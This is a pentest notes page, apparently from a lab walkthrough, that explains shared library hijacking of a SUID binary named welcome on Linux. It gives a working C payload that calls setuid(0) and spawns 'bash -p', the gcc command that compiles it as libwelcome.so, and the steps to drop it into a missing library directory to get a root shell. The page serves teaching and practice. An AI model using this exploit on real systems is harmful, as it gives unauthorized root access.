---
title: "libwelcome.so Shared Library Hijacking | Linux Privilege Escalation"
description: >-
  Shared Library Hijacking (libwelcome.so) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: link
layout:
  title:
    visible: true
---

# libwelcome.so Hijacking

## What It Is

Shared library hijacking abuses the dynamic loader when a privileged binary loads a missing, writable, or attacker-controlled shared object. A malicious `.so` can execute code with the privileges of the loading process. This specific page focuses on **Shared Library Hijacking (libwelcome.so)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
ldd <binary>
strace -f <binary> 2>&1 | grep -i open
```

## Examples
<details>

<summary>Vulnerable machinery website <a href="https://attackdefense.com/challengedetails?cid=90"><strong>attackdefense</strong></a><strong>:</strong></summary>



</details>

Search for files with [SUID](../suid/README.md) permissions:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206224757.png" alt=""><figcaption></figcaption></figure>

If the library search path were writable, we could place `libwelcome.so` directly in the directory loaded by the binary.

<figure><img src="../../.gitbook/assets/Pasted image 20231206225136.png" alt=""><figcaption></figcaption></figure>

By examining the configuration files, we can see that the library path points to a directory that does not exist: `/home/student/lib`.

<figure><img src="../../.gitbook/assets/Pasted image 20231206225437.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231206225516.png" alt=""><figcaption></figcaption></figure>

Create the missing `lib` directory and place a controlled `test.c` payload there:

<figure><img src="../../.gitbook/assets/Pasted image 20231206230137.png" alt=""><figcaption></figcaption></figure>

This `test.c` payload spawns a Bash shell as root when the privileged binary loads it:

```c
#include <stdio.h>
#include <unistd.h>

int welcome(){
        setuid(0);
        setgid(0);
        system("bash -p");
        return 0;
}
```

Compile the payload as the expected `libwelcome.so` shared object:

```bash
gcc -fPIC -shared test.c -o libwelcome.so
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206230751.png" alt=""><figcaption></figcaption></figure>

Move the compiled shared object into the missing `lib` directory and confirm that the binary resolves it:

```bash
ldd /usr/bin/welcome
mv libwelcome.so lib
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206231008.png" alt=""><figcaption></figcaption></figure>

Run `/usr/bin/welcome` again. The binary loads the malicious library and returns a Bash shell as root:

<figure><img src="../../.gitbook/assets/Pasted image 20231206231427.png" alt=""><figcaption></figcaption></figure>
